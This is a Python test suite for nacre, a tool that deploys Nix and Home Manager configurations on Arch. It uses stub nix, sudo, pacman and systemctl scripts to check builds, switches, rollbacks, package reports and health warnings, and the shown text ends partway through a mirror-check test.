# pyright: standard
"""Run the built nacre command against fake nix, sudo and Home Manager state."""

import datetime
import errno
import json
import os
import pty
import pwd
import re
import select
import shutil
import signal
import subprocess
import sys
import tempfile
import time
import tomllib
import unittest
from pathlib import Path

PACKAGE_SOURCE = Path(sys.argv.pop())
NACRE = sys.argv.pop()
NIX = shutil.which("nix") or ""
# The question of the AUR review.
QUESTION = "[a]ccept"
# The locked commit of most flag cases: one verified source.
FLAG_BASE = {
    "version": "1.0-1",
    "extra": "\tsource = https://example.org/x-1.tar.gz\n\tsha256sums = 0123\n",
}
if not NIX:
    raise RuntimeError("nix is required for installer fixtures")


def table_cells(stdout: str) -> list[list[str]]:
    """The cells of the first table: columns are two or more spaces apart."""
    return [
        re.split(r"\s{2,}", line.strip())
        for line in stdout.split("\n\n")[0].splitlines()[1:]
    ]


class NacreTests(unittest.TestCase):
    def setUp(self):
        temporary = tempfile.TemporaryDirectory()
        self.addCleanup(temporary.cleanup)
        self.root = Path(temporary.name)
        self.home = self.root / "home"
        self.flake = self.home / ".config/nacre"
        self.flake.mkdir(parents=True)
        (self.flake / "flake.nix").write_text("{}")
        self.calls = self.root / "calls"
        bin_dir = self.root / "bin"
        bin_dir.mkdir()
        artifact = self.root / "artifact/bin"
        artifact.mkdir(parents=True)
        self.script(
            artifact / "fixture-deployment",
            f'echo "deploy $*" >> {self.calls}\n'
            '[[ $# -ne 0 || -z ${SWITCH_STATUS:-} ]] || exit "$SWITCH_STATUS"\n'
            'exit "${DEPLOY_STATUS:-0}"',
        )
        self.script(
            bin_dir / "nix",
            f'echo "nix $*" >> {self.calls}\n'
            # A machine without AUR packages, unless a test declares some.
            'if [[ " $* " == *"lib.packageManifest"* && -z ${FAKE_EVAL:-} ]]; then\n'
            '  echo "[]"; exit 0\n'
            "fi\n"
            'if [[ " $* " == *" eval "* && -n ${NACRE_TEST_STORE:-} ]]; then\n'
            f'  exec {NIX} --store "$NACRE_TEST_STORE" "$@"\n'
            "fi\n"
            'if [[ -n ${NACRE_TEST_TRACKED:-} && " $* " == *" build "* ]]; then\n'
            '  git -C "$NACRE_TEST_TRACKED" ls-files --error-unmatch -- runners/frontend.toml '
            "runners/base.toml runners/ca/public.crt > /dev/null || exit 91\n"
            "fi\n"
            'if [[ " $* " == *" flake update "* ]]; then\n'
            "  prev=; for a; do [[ $prev == --flake ]] && dir=$a; prev=$a; done\n"
            '  [[ -z ${FAKE_LOCK:-} ]] || cp "$FAKE_LOCK" "$dir/flake.lock"\n'
            '  exit "${FAKE_UPDATE_STATUS:-0}"\n'
            "fi\n"
            'if [[ " $* " == *" eval "* && " $* " == *"arch.patched"* ]]; then\n'
            '  [[ -n ${FAKE_PATCHED:-} ]] && cat "$FAKE_PATCHED" || echo "[]"; exit 0\n'
            "fi\n"
            'if [[ " $* " == *" eval "* && " $* " == *"arch.mirrors"* ]]; then\n'
            '  [[ -n ${FAKE_MIRRORS:-} ]] && cat "$FAKE_MIRRORS" || echo "[]"; exit 0\n'
            "fi\n"
            'if [[ " $* " == *" eval "* && -n ${FAKE_EVAL:-} ]]; then\n'
            '  [[ -z ${FAKE_EVAL_ERROR:-} ]] || { echo "$FAKE_EVAL_ERROR" >&2; exit 1; }\n'
            '  cat "$FAKE_EVAL"; exit 0\n'
            "fi\n"
            'if [[ " $* " == *" run "* ]]; then\n'
            "  prev=; for a; do [[ $prev == --switch-report ]] && report=$a; prev=$a; done\n"
            '  [[ -z ${FAKE_REPORT:-} || -z ${report:-} ]] || echo "$FAKE_REPORT" > "$report"\n'
            "  [[ -z ${FAKE_INTERRUPT:-} ]] || kill -INT 0\n"
            "fi\n"
            '[[ -z ${NIX_STATUS:-} ]] || exit "$NIX_STATUS"\n'
            f'[[ " $* " != *" --print-out-paths "* ]] || echo {self.root / "artifact"}',
        )
        self.script(bin_dir / "sudo", f'echo "sudo $*" >> {self.calls}')
        self.env = {
            "HOME": str(self.home),
            "PATH": f"{bin_dir}:{os.environ['PATH']}",
            "NO_COLOR": "1",
        }

    def script(self, path, body):
        path.write_text(f"#!{shutil.which('bash')}\n" + body + "\n")
        path.chmod(0o755)

    def run_nacre(self, *args, **env):
        return subprocess.run(
            [NACRE, *args], env=self.env | env, capture_output=True, text=True
        )

    def recorded(self):
        return self.calls.read_text().splitlines() if self.calls.exists() else []

    def run_nacre_tty(self, *args, **env):
        master, slave = pty.openpty()
        try:
            result = subprocess.run(
                [NACRE, *args],
                env=(self.env | env),
                stdin=subprocess.DEVNULL,
                stdout=slave,
                stderr=slave,
                timeout=10,
            )
        finally:
            os.close(slave)
        output = bytearray()
        try:
            while True:
                try:
                    chunk = os.read(master, 65536)
                except OSError as error:
                    if error.errno != errno.EIO:
                        raise
                    break
                if not chunk:
                    break
                output.extend(chunk)
        finally:
            os.close(master)
        return result.returncode, output.decode().replace("\r\n", "\n")

    def test_cached_build_reports_artifact_only_after_success(self):
        result = self.run_nacre("build")
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertIn(str(self.root / "artifact"), result.stdout)
        failed = self.run_nacre("build", NIX_STATUS="7")
        self.assertEqual(failed.returncode, 7)
        self.assertEqual(failed.stdout, "")
        self.assertFalse(any(call.startswith("deploy") for call in self.recorded()))

    def test_native_output_colors_follow_terminal_policy(self):
        self.env.pop("NO_COLOR")
        self.env["TERM"] = "xterm-256color"
        self.env["NACRE_ROOT"] = str(self.root)
        for args in (
            ("--version",),
            ("status",),
            ("build",),
            ("--dir", str(self.root), "build"),
        ):
            with self.subTest(args=args):
                plain = self.run_nacre(*args)
                expected = plain.stdout + plain.stderr
                code, colored = self.run_nacre_tty(*args)
                self.assertEqual(code, plain.returncode)
                self.assertIn("\033[", colored)
                self.assertEqual(re.sub(r"\033\[[0-9;]*m", "", colored), expected)
                self.assertNotIn("\033", expected)
                for disabled in ({"NO_COLOR": ""}, {"TERM": "dumb"}, {"CI": "1"}):
                    code, output = self.run_nacre_tty(*args, **disabled)
                    self.assertEqual(code, plain.returncode)
                    self.assertEqual(output, expected)

    def test_entrypoint_never_writes_bytecode_beside_its_package(self):
        package = self.root / "nacre"
        shutil.copytree(PACKAGE_SOURCE, package)
        package.chmod(0o755)
        cli = package / "cli.py"
        cli.chmod(0o644)
        cli.write_text(cli.read_text().replace("@version@", "fixture-bytecode-check"))
        # Nix Python loads .pth files from NIX_PYTHONPATH even with -I. Put a
        # writable package first, so store permissions cannot hide a write.
        (self.root / "first.pth").write_text(
            f"import sys; sys.path.insert(0, {str(self.root)!r})\n"
        )
        result = self.run_nacre("--version", NIX_PYTHONPATH=str(self.root))
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertIn("nacre fixture-bytecode-check", result.stdout)
        self.assertEqual(list(package.rglob("*.pyc")), [])

    def test_checkout_resolution(self):
        other = self.root / "other"
        other.mkdir()
        (other / "flake.nix").write_text("{}")
        self.run_nacre("build")
        self.assertIn(f"{self.flake}#deployment", self.recorded()[-1])
        self.run_nacre("build", NACRE_DIR=str(other))
        self.assertIn(f"{other}#deployment", self.recorded()[-1])
        self.run_nacre("build", NACRE_DIR="")
        self.assertIn(f"{self.flake}#deployment", self.recorded()[-1])
        result = self.run_nacre("--dir", str(self.root), "build")
        self.assertEqual(result.returncode, 2)
        self.assertIn("no checkout found", result.stderr)

    def test_deployment_modes_and_recorded_switches(self):
        state = self.home / ".local/state/nacre/last-switch"
        for command, expected in (
            ("plan", "deploy --plan"),
            ("uninstall", "deploy --uninstall"),
            ("switch", "deploy"),
        ):
            with self.subTest(command):
                state.unlink(missing_ok=True)
                result = self.run_nacre(command)
                self.assertEqual(result.returncode, 0, result.stderr)
                self.assertEqual(self.recorded()[-1].rstrip(), expected)
                self.assertEqual(state.exists(), command == "switch")
        state.unlink()
        result = self.run_nacre("forget", "file:hosts")
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(self.recorded()[-1].rstrip(), "deploy --forget file:hosts")
        self.assertFalse(state.exists())
        for args in (["forget"], ["forget", "a", "b"]):
            with self.subTest(args):
                self.assertEqual(self.run_nacre(*args).returncode, 2)
        result = self.run_nacre("--verbose", "upgrade", "system", DEPLOY_STATUS="3")
        # checkhealth reports after an update; the update's status stays the result.
        self.assertEqual(result.returncode, 3)
        self.assertRegex(result.stdout, r"(?m)^(ok|warn) +pending ")
        deployments = [call for call in self.recorded() if call.startswith("deploy")]
        self.assertEqual(deployments[-1], "deploy --update --verbose")
        self.assertFalse(state.exists())

    def test_input_overrides_reach_every_nix_call(self):
        override = ("--override-input", "nacre", "path:/src/nacre")
        self.assertEqual(self.run_nacre(*override, "switch").returncode, 0)
        self.assertEqual(self.run_nacre(*override, "check").returncode, 0)
        nix_calls = [call for call in self.recorded() if call.startswith("nix ")]
        self.assertEqual(len(nix_calls), 2)
        for call in nix_calls:
            self.assertIn(" ".join(override), call)
        self.assertEqual(self.run_nacre("--override-input", "nacre").returncode, 2)

    def test_noctalia_uses_the_checkout_and_input_overrides(self):
        override = ("--override-input", "nacre", "path:/src/nacre")
        self.assertEqual(self.run_nacre(*override, "noctalia", "deploy").returncode, 0)
        tail = self.recorded()[-1].split(" -- ", 1)[1]
        self.assertEqual(tail, f"deploy --repo {self.flake} {' '.join(override)}")
        self.run_nacre(*override, "noctalia", "capture", "--repo", "/elsewhere")
        tail = self.recorded()[-1].split(" -- ", 1)[1]
        self.assertEqual(
            tail, "capture --repo /elsewhere --override-input nacre path:/src/nacre"
        )

    def test_noctalia_deploy_on_nixos_records_the_switch(self):
        (self.root / "etc").mkdir(exist_ok=True)
        (self.root / "etc/NIXOS").write_text("")
        self.env["NACRE_ROOT"] = str(self.root)
        state = self.home / ".local/state/nacre/last-switch"
        deployment = "/nix/store/0000-fixture-deployment"
        # A switch whose verification failed: the record and the tool's status.
        result = self.run_nacre(
            "noctalia", "deploy", FAKE_REPORT=deployment, NIX_STATUS="1"
        )
        self.assertEqual(result.returncode, 1)
        self.assertEqual(state.read_text().split()[1:], ["unknown", deployment])
        # No switch: the record stays.
        state.write_text("earlier\n")
        result = self.run_nacre("noctalia", "deploy", "--dry-run")
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(state.read_text(), "earlier\n")
        # An interrupt after the switch: nacre still records it; the tool dies
        # by SIGINT, which shows that it kept the default action.
        interrupted = subprocess.run(
            [NACRE, "noctalia", "deploy"],
            env=self.env | {"FAKE_REPORT": deployment, "FAKE_INTERRUPT": "1"},
            capture_output=True,
            text=True,
            start_new_session=True,
        )
        self.assertEqual(interrupted.returncode, 130, interrupted.stderr)
        self.assertEqual(state.read_text().split()[2], deployment)
        # The record names the checkout that the tool built.
        other = self.root / "other"
        other.mkdir()
        git = ["git", "-C", str(other), "-c", "user.name=t", "-c", "user.email=t@t"]
        subprocess.run([*git, "init", "-q"], check=True)
        subprocess.run(
            [*git, "commit", "-q", "--allow-empty", "-m", "init"], check=True
        )
        head = subprocess.run(
            [*git, "rev-parse", "--short", "HEAD"],
            capture_output=True,
            text=True,
            check=True,
        ).stdout.strip()
        result = self.run_nacre(
            "noctalia", "deploy", "--repo", str(other), FAKE_REPORT=deployment
        )
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(state.read_text().split()[1], head)

    def test_failed_build_never_deploys(self):
        result = self.run_nacre("switch", NIX_STATUS="1")
        self.assertNotEqual(result.returncode, 0)
        self.assertFalse(any(call.startswith("deploy") for call in self.recorded()))

    def test_upgrade_system_moves_the_locked_date_to_yesterday(self):
        yesterday = (
            datetime.datetime.now(datetime.UTC).date() - datetime.timedelta(days=1)
        ).isoformat()
        configuration = self.flake / "configuration.nix"
        for before, after in (
            ("2020-01-01", yesterday),
            ("2999-01-01", "2999-01-01"),
        ):
            with self.subTest(before=before):
                configuration.write_text(f'{{\n  arch.snapshot = "{before}";\n}}\n')
                result = self.run_nacre("upgrade", "system", NACRE_ROOT=str(self.root))
                self.assertEqual(result.returncode, 0, result.stderr)
                self.assertIn(f'arch.snapshot = "{after}";', configuration.read_text())
                self.assertIn("deploy --update", self.recorded())

    def test_iso_bootstrap_keeps_the_date_of_its_base_installation(self):
        configuration = self.flake / "configuration.nix"
        configuration.write_text('{\n  arch.snapshot = "2020-01-01";\n}\n')
        result = self.run_nacre(
            "upgrade", "system", NACRE_ROOT=str(self.root), NACRE_KEEP_SNAPSHOT="1"
        )
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertIn('arch.snapshot = "2020-01-01";', configuration.read_text())
        self.assertIn("deploy --update", self.recorded())

    def system_generations(self, profile):
        """System generations 3, 5 and 7 of `profile`; 7 is current."""
        profiles = self.root / "nix/var/nix/profiles"
        profiles.mkdir(parents=True, exist_ok=True)
        for number in (3, 5, 7):
            generation = self.root / f"system-{number}"
            (generation / "bin").mkdir(parents=True)
            self.script(
                generation / "bin/fixture-deployment",
                f'echo "deployment {number} $*" >> {self.calls}',
            )
            (profiles / f"{profile}-{number}-link").symlink_to(generation)
        (profiles / profile).symlink_to(f"{profile}-7-link")
        return profiles / profile

    def test_rollback_runs_an_earlier_arch_deployment(self):
        env = {"NACRE_ROOT": str(self.root)}
        current = self.system_generations("nix-config-system")
        listing = self.run_nacre("generations", **env)
        self.assertEqual(listing.returncode, 0, listing.stderr)
        self.assertEqual(
            [line.split()[:2] for line in listing.stdout.splitlines()][-1], ["*", "7"]
        )
        self.assertEqual(self.run_nacre("rollback", **env).returncode, 0)
        self.assertEqual(self.recorded(), ["deployment 5 --update"])
        self.run_nacre("rollback", "3", **env)
        self.assertEqual(self.recorded()[-1], "deployment 3 --update")
        current.unlink()
        current.symlink_to("nix-config-system-3-link")
        result = self.run_nacre("rollback", **env)
        self.assertEqual(result.returncode, 1)
        self.assertIn("no system generation", result.stderr)

    def test_changes_lists_package_events_since_the_last_update(self):
        log = self.root / "var/log/pacman.log"
        log.parent.mkdir(parents=True)
        env = {"NACRE_ROOT": str(self.root)}
        result = self.run_nacre("changes", **env)
        self.assertEqual(result.returncode, 2)
        self.assertIn("--since", result.stderr)

        def at(minutes):
            when = datetime.datetime.now().astimezone()
            return (when + datetime.timedelta(minutes=minutes)).strftime(
                "%Y-%m-%dT%H:%M:%S%z"
            )

        log.write_text(
            f"[{at(-60)}] [ALPM] upgraded before (1-1 -> 1-2)\n"
            f"[{at(-60)}] [PACMAN] Running 'pacman -Syu'\n"
        )
        self.run_nacre("upgrade", "system", DEPLOY_STATUS="75", **env)
        with log.open("a") as stream:
            stream.write(
                f"[{at(1)}] [ALPM] upgraded kitty (0.48.2-1 -> 0.49.2-1)\n"
                f"[{at(1)}] [ALPM] installed claude-code (2.1-1)\n"
                f"[{at(1)}] [ALPM] removed kvantum (1.1-1)\n"
                f"[{at(1)}] [ALPM] upgraded hyprland (0.56.2-3 -> 0.56.2-4)\n"
            )
        result = self.run_nacre("changes", **env)
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertNotIn("before", result.stdout)
        lines = [line.split() for line in result.stdout.splitlines()]
        self.assertEqual(
            lines[2:],
            [
                ["Upgraded", "(2)"],
                ["hyprland", "0.56.2-3", "->", "0.56.2-4"],
                ["kitty", "0.48.2-1", "->", "0.49.2-1"],
                [],
                ["Installed", "(1)"],
                ["claude-code", "2.1-1"],
                [],
                ["Removed", "(1)"],
                ["kvantum", "1.1-1"],
            ],
        )
        result = self.run_nacre("changes", "--since", at(-90)[:10], **env)
        self.assertIn("before", result.stdout)

    def test_doctor_reports_what_needs_attention(self):
        (self.root / "manifest.json").write_text("[]")
        env = {
            "NACRE_ROOT": str(self.root),
            "FAKE_EVAL": str(self.root / "manifest.json"),
        }
        bin_dir = self.root / "bin"
        self.script(bin_dir / "uname", 'echo "${KERNEL:-7.2.11-arch1-1}"')
        (self.root / "usr/lib/modules/7.2.11-arch1-1").mkdir(parents=True)
        self.script(
            bin_dir / "systemctl",
            'case "$*" in\n'
            '  "--failed --output=json") echo "${FAILED:-[]}" ;;\n'
            '  "--user --failed --output=json") echo "[]" ;;\n'
            '  "--user is-active graphical-session.target") echo active ;;\n'
            '  "--user show "*)\n'
            '    printf "Id=watch.path\\nActiveState=%s\\nInactiveExitTimestampMonotonic=%s\\n" \\\n'
            '      "${WATCH_STATE:-active}" "${WATCH_STARTED:-5}" ;;\n'
            "  *) exit 1 ;;\n"
            "esac",
        )
        wants = self.home / ".config/systemd/user/graphical-session.target.wants"
        wants.mkdir(parents=True)
        (wants / "watch.path").symlink_to("/nix/store/fixture-home-files/watch.path")
        files = self.root / "generation-1/home-files/.config/kitty"
        files.mkdir(parents=True)
        (files / "kitty.conf").write_text("")
        # A development link: the store link points to a local path.
        source = self.home / "src/p10k.zsh"
        source.parent.mkdir(parents=True)
        source.write_text("")
        (self.root / "store").mkdir()
        (self.root / "store/hm_p10k.zsh").symlink_to(source)
        (self.root / "generation-1/home-files/.p10k.zsh").symlink_to(
            self.root / "store/hm_p10k.zsh"
        )
        profiles = self.home / ".local/state/nix/profiles"
        profiles.mkdir(parents=True)
        (profiles / "home-manager-1-link").symlink_to(self.root / "generation-1")
        (profiles / "home-manager").symlink_to("home-manager-1-link")
        self.run_nacre("switch", **env)

        result = self.run_nacre("checkhealth", **env)
        self.assertEqual(result.returncode, 0, result.stdout)
        self.assertTrue(
            all(line.startswith("ok") for line in result.stdout.splitlines())
        )

        snapshot = self.flake / "homes" / pwd.getpwuid(os.getuid()).pw_name
        (snapshot / "noctalia").mkdir(parents=True)
        (snapshot / "noctalia/config.toml").write_text("")
        self.script(
            bin_dir / "noctalia-config",
            'echo "Uncaptured Noctalia changes in: bar; run nacre noctalia capture"\n'
            "exit 3",
        )
        (snapshot / "noctalia/config.toml").unlink()
        baseline_only = self.run_nacre("checkhealth", **env)
        self.assertIn("Uncaptured Noctalia changes in: bar", baseline_only.stdout)

        pending = self.root / "var/lib/nix-config/arch"
        pending.mkdir(parents=True)
        (pending / "hotspot.pending").write_text("")
        (self.home / ".config/kitty").mkdir(parents=True)
        (self.home / ".config/kitty/kitty.conf.bak").write_text("")
        source.unlink()
        result = self.run_nacre(
            "checkhealth",
            KERNEL="7.2.6-arch2-1",
            FAILED='[{"unit": "broken.service", "active": "failed"}]',
            WATCH_STATE="inactive",
            WATCH_STARTED="0",
            **env,
        )
        self.assertEqual(result.returncode, 1)
        warnings = {
            line.split()[1]: line
            for line in result.stdout.splitlines()
            if line.startswith("warn")
        }
        self.assertEqual(
            sorted(warnings),
            [
                "develop",
                "failed",
                "kernel",
                "leftover",
                "noctalia",
                "pending",
                "started",
            ],
        )
        self.assertIn(f"~/.p10k.zsh -> {source}", warnings["develop"])
        self.assertIn("Uncaptured Noctalia changes in: bar", warnings["noctalia"])
        self.assertIn("hotspot", warnings["pending"])
        self.assertIn("7.2.6-arch2-1", warnings["kernel"])
        self.assertIn("broken.service", warnings["failed"])
        self.assertIn("watch.path", warnings["started"])
        self.assertIn("~/.config/kitty/kitty.conf.bak", warnings["leftover"])

    def packages_fixture(self):
        """A package manifest, pacman state and an active home generation."""
        user = pwd.getpwuid(os.getuid()).pw_name

        def row(name, native, manager, owner, kind, homes=()):
            return {
                "name": name,
                "native": native,
                "manager": manager,
                "owner": owner,
                "kind": kind,
                "hold": kind == "hold-only",
                "homes": list(homes),
            }

        manifest = [
            row("ripgrep", "ripgrep", "pacman", "machine", "machine"),
            row("zsh", "zsh", "pacman", "base", "required"),
            row("zen-browser", "zen-browser-bin", "aur", "desktop", "default"),
            row("sunshine", "sunshine", "lizardbyte", "sunshine", "required"),
            row("linux", "linux", "pacman", "machine", "hold-only"),
            row("onlyoffice", "onlyoffice-bin", "aur", "machine", "machine"),
            row("fixture-app", "fixture-app", "pacman", "machine", "machine"),
            row("gh", "github-cli", "home-manager", "profile-dev", "default", [user]),
            row("bat", "bat", "home-manager", "profile-base", "default", [user]),
            row("jq", "jq", "home-manager", "profile-base", "default", [user]),
            row("yq", "yq", "home-manager", "machine", "machine", ["someone-else"]),
            row("nacre", None, "home-manager", "nacre", "required", [user]),
            # A home's own gh and jq: a name with two rows.
            row("gh", None, "home-manager", "home-manager", "home", [user]),
            row("jq", None, "home-manager", "home-manager", "home", [user]),
        ]
        (self.root / "manifest.json").write_text(json.dumps(manifest))
        pacman = self.root / "pacman"
        pacman.mkdir()
        # -Qqe: explicit; -Qqm: foreign; -Qq: all installed.
        explicit = [
            "zsh",
            "linux",
            "sunshine",
            "onlyoffice-bin",
            "fixture-app",
            "github-cli",
            "jq",
            "vim",
        ]
        (pacman / "e").write_text("\n".join(explicit) + "\n")
        (pacman / "m").write_text("fixture-app\nzen-browser-bin\n")
        (pacman / "all").write_text("\n".join([*explicit, "bat"]) + "\n")
        self.script(
            self.root / "bin/pacman",
            # pacman translates its labels unless LC_ALL=C.
            '[ "$LC_ALL" = C ] && label="Required By" || label="被需要"\n'
            f'case "$*" in\n'
            f"  -Qqe) cat {pacman / 'e'} ;;\n"
            f"  -Qqm) cat {pacman / 'm'} ;;\n"
            f"  -Qq) cat {pacman / 'all'} ;;\n"
            '  "-Qi onlyoffice-bin") echo "$label     : fixture-suite  fixture-viewer" ;;\n'
            '  "-Qi "*) echo "$label     : None" ;;\n'
            "  *) exit 1 ;;\n"
            "esac",
        )
        generation = self.root / "generation-3"
        generation.mkdir()
        (generation / "nacre-packages.json").write_text(
            json.dumps(["bat", "gh", "nacre"])
        )
        # The home's own jq leaves the declared jq pending.
        (generation / "nacre-home-packages.json").write_text(json.dumps(["gh", "jq"]))
        profiles = self.home / ".local/state/nix/profiles"
        profiles.mkdir(parents=True)
        (profiles / "home-manager-3-link").symlink_to(generation)
        (profiles / "home-manager").symlink_to("home-manager-3-link")
        return {"FAKE_EVAL": str(self.root / "manifest.json")}

    def test_packages_lists_each_package_with_its_manager_and_state(self):
        result = self.run_nacre("packages", **self.packages_fixture())
        self.assertEqual(result.returncode, 0, result.stderr)
        cells = table_cells(result.stdout)
        rows = {cell[0]: cell for cell in cells if cell[4] != "home"}
        home = {cell[0]: cell for cell in cells if cell[4] == "home"}
        self.assertEqual(home["jq"][-1], "in this home")
        self.assertEqual(
            rows["ripgrep"],
            ["ripgrep", "ripgrep", "pacman", "machine", "machine", "missing"],
        )
        self.assertEqual(rows["zsh"][-1], "installed")
        self.assertEqual(rows["zen-browser"][1:3], ["zen-browser-bin", "AUR"])
        self.assertEqual(rows["sunshine"][2], "LizardByte")
        self.assertEqual(rows["linux"][-2:], ["hold-only", "installed"])
        self.assertEqual(
            rows["gh"],
            [
                "gh",
                "github-cli",
                "Home Manager",
                "profile-dev",
                "default",
                "in this home",
            ],
        )
        self.assertEqual(rows["jq"][-1], "pending")
        self.assertEqual(rows["yq"][-1], "not in this home")
        self.assertEqual(rows["nacre"][1:5], ["-", "Home Manager", "nacre", "required"])
        self.assertEqual(len(rows), 12)

    def test_packages_reports_unmanaged_and_duplicate_packages(self):
        result = self.run_nacre("packages", **self.packages_fixture())
        self.assertEqual(result.returncode, 0, result.stderr)
        sections = {
            block.splitlines()[0].split()[0]: block.splitlines()[1:]
            for block in result.stdout.split("\n\n")[1:]
        }
        self.assertEqual([line.split()[0] for line in sections["Unmanaged"]], ["vim"])
        self.assertEqual(
            sorted(line.split()[0] for line in sections["Duplicates"]),
            ["fixture-app", "gh", "onlyoffice"],
        )

    def test_packages_prints_the_report_as_json(self):
        result = self.run_nacre("packages", "--json", **self.packages_fixture())
        self.assertEqual(result.returncode, 0, result.stderr)
        report = json.loads(result.stdout)
        self.assertEqual(set(report), {"packages", "unmanaged", "duplicates"})
        self.assertEqual(
            [row["name"] for row in report["packages"]],
            sorted(row["name"] for row in report["packages"]),
        )
        rows = {row["name"]: row for row in report["packages"] if row["kind"] != "home"}
        self.assertEqual(
            rows["ripgrep"],
            {
                "name": "ripgrep",
                "native": "ripgrep",
                "manager": "pacman",
                "owner": "machine",
                "kind": "machine",
                "hold": False,
                "state": "missing",
            },
        )
        self.assertEqual(rows["zen-browser"]["manager"], "aur")
        self.assertEqual(rows["gh"]["state"], "in this home")
        self.assertEqual(rows["nacre"]["native"], None)
        self.assertEqual(rows["linux"]["hold"], True)
        self.assertEqual(report["unmanaged"], ["vim"])
        self.assertEqual(
            sorted(entry["name"] for entry in report["duplicates"]),
            ["fixture-app", "gh", "onlyoffice"],
        )
        self.assertEqual(set(report["duplicates"][0]), {"name", "reason"})

    def test_packages_reads_the_fixture_manifest_and_home_generation(self):
        # The fixture machine's real manifest and home generation.
        manifest = os.environ["NACRE_FIXTURE_MANIFEST"]
        generation = os.environ["NACRE_FIXTURE_GENERATION"]
        profiles = self.home / ".local/state/nix/profiles"
        profiles.mkdir(parents=True)
        (profiles / "home-manager-1-link").symlink_to(generation)
        (profiles / "home-manager").symlink_to("home-manager-1-link")
        self.script(self.root / "bin/pacman", "exit 0")
        result = self.run_nacre("packages", FAKE_EVAL=manifest)
        self.assertEqual(result.returncode, 0, result.stderr)
        # A name can have two rows, one of kind home.
        cells = table_cells(result.stdout)
        rows = {cell[0]: cell for cell in cells if cell[4] != "home"}
        home = {cell[0]: cell for cell in cells if cell[4] == "home"}
        for name in ("nacre", "noctalia-config", "nix-output-monitor"):
            with self.subTest(name):
                self.assertEqual(rows[name][2], "Home Manager")
                self.assertEqual(rows[name][5], "in this home")
        # The platform installs the packages of a profile, not the home.
        self.assertEqual(rows["neovim"][1:3], ["neovim", "pacman"])
        self.assertEqual(rows["gh"][1:3], ["github-cli", "pacman"])
        for name in ("fzf", "git", "password-store", "zsh"):
            with self.subTest(name):
                self.assertEqual(home[name][1:4], ["-", "Home Manager", "home-manager"])
                self.assertEqual(home[name][5], "in this home")
        self.assertNotIn("noctalia-config", home)
        self.assertEqual(rows["nacre"][1], "-")
        # A Home Manager package keeps its Arch name for duplicate detection.
        self.assertEqual(rows["nix-output-monitor"][1], "nix-output-monitor")
        self.assertEqual(rows["sunshine"][2], "LizardByte")
        self.assertEqual(rows["zsh"][4:], ["required", "missing"])

    def test_checkhealth_reports_duplicate_managers(self):
        env = self.packages_fixture() | {"NACRE_ROOT": str(self.root)}
        result = self.run_nacre("checkhealth", **env)
        self.assertEqual(result.returncode, 1)
        found = [
            line
            for line in result.stdout.splitlines()
            if line.split()[1:2] == ["packages"]
        ]
        self.assertEqual(len(found), 1, result.stdout)
        self.assertTrue(found[0].startswith("warn"))
        self.assertIn("gh", found[0])
        self.assertIn("pacman -Rns github-cli", found[0])
        self.assertIn("pacman -Rns fixture-app", found[0])
        self.assertIn("onlyoffice", found[0])
        self.assertIn("fixture-suite fixture-viewer", found[0])
        self.assertNotIn("pacman -Rns onlyoffice-bin", found[0])

        env["FAKE_EVAL_ERROR"] = "error: fixture evaluation failure"
        result = self.run_nacre("checkhealth", **env)
        self.assertEqual(result.returncode, 1)
        self.assertNotIn("Traceback", result.stderr)
        found = [
            line
            for line in result.stdout.splitlines()
            if line.split()[1:2] == ["packages"]
        ]
        self.assertEqual(len(found), 1, result.stdout)
        self.assertTrue(found[0].startswith("warn"))
        self.assertIn("fixture evaluation failure", found[0])

    def test_checkhealth_reports_a_patched_package_that_differs(self):
        declared = self.root / "patched.json"
        declared.write_text(
            json.dumps(
                [{"name": "noctalia", "version": "5.6.0-2.1", "marker": "source-1"}]
            )
        )
        marker = self.root / "usr/share/noctalia/nacre-source"
        marker.parent.mkdir(parents=True)
        status = self.root / "pacman-status"
        # Replaces the pacman of the package fixture.
        env = self.packages_fixture() | {
            "NACRE_ROOT": str(self.root),
            "FAKE_PATCHED": str(declared),
        }
        self.script(
            self.root / "bin/pacman",
            f'case "$*" in\n'
            f'  "-Q noctalia") sed -n 1p {status} ;;\n'
            f'  "-Sddp --print-format %v noctalia") sed -n 2p {status} ;;\n'
            "  *) exit 1 ;;\n"
            "esac",
        )
        cases = (
            ("noctalia 5.6.0-2.1", "source-1", "5.6.0-2", None),
            ("noctalia 5.6.0-2", "", "5.6.0-2", "run nacre upgrade system"),
            ("noctalia 5.6.0-2.1", "source-0", "5.6.0-2", "run nacre upgrade system"),
            (
                "noctalia 5.6.0-2.1",
                "source-1",
                "5.6.0-3",
                "repository has 5.6.0-3, the patch follows 5.6.0-2; "
                "adopt a Nacre that follows",
            ),
            (
                "noctalia 5.6.0-2.1",
                "source-1",
                "5.5.0-1",
                "repository has the older 5.5.0-1, the patch follows 5.6.0-2; "
                "run nacre upgrade system later",
            ),
        )
        for installed, source, repository, problem in cases:
            with self.subTest(
                installed=installed, source=source, repository=repository
            ):
                marker.write_text(source + "\n")
                status.write_text(f"{installed}\n{repository}\n")
                result = self.run_nacre("checkhealth", **env)
                found = [
                    line
                    for line in result.stdout.splitlines()
                    if line.split()[1:2] == ["patched"]
                ]
                self.assertEqual(len(found), 1, result.stdout)
                if problem is None:
                    self.assertTrue(found[0].startswith("ok"), found[0])
                else:
                    self.assertTrue(found[0].startswith("warn"), found[0])
                    if repository == "5.5.0-1":
                        self.assertNotIn("adopt a Nacre", found[0])
                    self.assertIn(problem, found[0])

    def test_checkhealth_names_an_unreachable_or_stale_mirror(self):
        now = int(time.time())
        roots = {}
        for name, lastsync in (
            ("missing", None),
            ("stale", str(now - 2 * 86400)),
            ("garbled", "x"),
            ("fresh", str(now)),
        ):
            root = self.root / "mirrors" / name
            if lastsync is not None:
                root.mkdir(parents=True)
                (root / "lastsync").write_text(lastsync + "\n")
            roots[name] = f"file://{root}"
        declared = self.root / "mirrors.json"
        env = {"NACRE_ROOT": str(self.root), "FAKE_MIRRORS": str(declared)}

        def mirror_lines(names):
            declared.write_text(
                json.dumps([f"{roots[name]}/$repo/os/$arch" for name in names])
            )
            result = self.run_nacre("checkhealth", **env)
            self.assertNotIn("Traceback", result.stderr)
            return result, [
                line
                for line in result.stdout.splitlines()
                if line.split()[1:2] == ["mirrors"]
            ]

        result, found = mirror_lines(["missing", "stale", "garbled", "fresh"])
